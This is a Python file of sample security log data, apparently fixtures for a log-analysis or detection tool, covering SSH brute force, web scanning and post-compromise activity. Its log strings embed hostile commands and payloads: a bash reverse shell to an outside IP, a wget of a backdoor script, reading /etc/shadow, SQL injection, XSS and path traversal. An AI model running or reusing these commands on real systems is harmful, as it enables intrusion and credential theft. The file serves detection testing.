import random
from datetime import datetime

AUTH_LOGS = [
    "2024-03-15T08:00:01Z WARN auth LOGIN_FAILED user=dave ip=185.220.101.45 service=ssh",
    "2024-03-15T08:00:02Z WARN auth LOGIN_FAILED user=dave ip=185.220.101.45 service=ssh",
    "2024-03-15T08:00:03Z WARN auth LOGIN_FAILED user=dave ip=185.220.101.45 service=ssh",
    "2024-03-15T08:00:04Z WARN auth LOGIN_FAILED user=dave ip=185.220.101.45 service=ssh",
    "2024-03-15T08:00:05Z WARN auth LOGIN_FAILED user=dave ip=185.220.101.45 service=ssh",
    "2024-03-15T08:00:06Z INFO auth LOGIN_SUCCESS user=dave ip=185.220.101.45 service=ssh",
    "2024-03-15T08:01:00Z INFO auth LOGIN_SUCCESS user=alice ip=10.0.1.5 service=vpn",
    "2024-03-15T08:03:00Z INFO auth SUDO_COMMAND user=dave ip=185.220.101.45 cmd='cat /etc/shadow'",
    "2024-03-15T08:05:00Z WARN auth LOGIN_FAILED user=root ip=203.0.113.42 service=ssh",
    "2024-03-15T08:05:01Z WARN auth LOGIN_FAILED user=root ip=203.0.113.42 service=ssh",
    "2024-03-15T08:05:02Z WARN auth LOGIN_FAILED user=admin ip=203.0.113.42 service=ssh",
    "2024-03-15T08:10:00Z INFO auth LOGIN_SUCCESS user=alice ip=61.2.69.142 service=vpn",
    "2024-03-15T08:10:30Z INFO auth LOGIN_SUCCESS user=alice ip=203.30.88.1 service=vpn",
    "2024-03-15T08:15:00Z INFO auth SUDO_COMMAND user=alice ip=10.0.1.5 cmd='tar -czf /tmp/data.tar.gz /var/db'",
]

WEB_LOGS = [
    '185.220.101.45 - - [15/Mar/2024] "GET /admin HTTP/1.1" 403 - "nikto/2.1.6"',
    '185.220.101.45 - - [15/Mar/2024] "GET /wp-admin HTTP/1.1" 404 - "nikto/2.1.6"',
    '10.0.1.5 - - [15/Mar/2024] "GET /api/users HTTP/1.1" 200 1024 "Mozilla/5.0"',
    '203.0.113.42 - - [15/Mar/2024] "GET /login?id=1 UNION SELECT * FROM users-- HTTP/1.1" 400 -',
    '192.168.1.100 - - [15/Mar/2024] "POST /search?q=<script>alert(1)</script> HTTP/1.1" 200 -',
    '10.0.1.5 - - [15/Mar/2024] "GET /files/../../../etc/passwd HTTP/1.1" 403 -',
    '203.0.113.42 - - [15/Mar/2024] "GET /api/data HTTP/1.1" 200 52428800 "curl/7.68"',
    '185.220.101.45 - - [15/Mar/2024] "GET /index.php HTTP/1.1" 200 - "sqlmap/1.7"',
]

PROCESS_LOGS = [
    "2024-03-15T08:20:00Z INFO process user=dave pid=1234 cmd='bash -i >& /dev/tcp/185.220.101.45/4444 0>&1'",
    "2024-03-15T08:22:00Z INFO process user=www-data pid=5678 cmd='python3 -c import socket'",
    "2024-03-15T08:25:00Z INFO process user=dave pid=9012 cmd='crontab -e'",
    "2024-03-15T08:30:00Z INFO process user=alice pid=3456 cmd='ls -la /home'",
    "2024-03-15T08:35:00Z INFO process user=dave pid=7890 cmd='wget http://185.220.101.45/backdoor.sh -O /tmp/x'",
    "2024-03-15T08:40:00Z INFO process user=root pid=1111 cmd='systemctl enable malware.service'",
]

ALL_LOGS = AUTH_LOGS + WEB_LOGS + PROCESS_LOGS


def get_sample_logs():
    return {"auth": AUTH_LOGS, "web": WEB_LOGS, "process": PROCESS_LOGS}


def get_random_log():
    log = random.choice(ALL_LOGS)
    now = datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%SZ")
    return log.replace("2024-03-15T", now[:11]).replace("[15/Mar/2024]", f"[{now[:10]}]")


def detect_source(line: str) -> str:
    line_lower = line.lower()
    if "http" in line_lower or '"get ' in line_lower or '"post ' in line_lower:
        return "web"
    if "cmd=" in line_lower or "process" in line_lower or "pid=" in line_lower:
        return "process"
    return "auth"
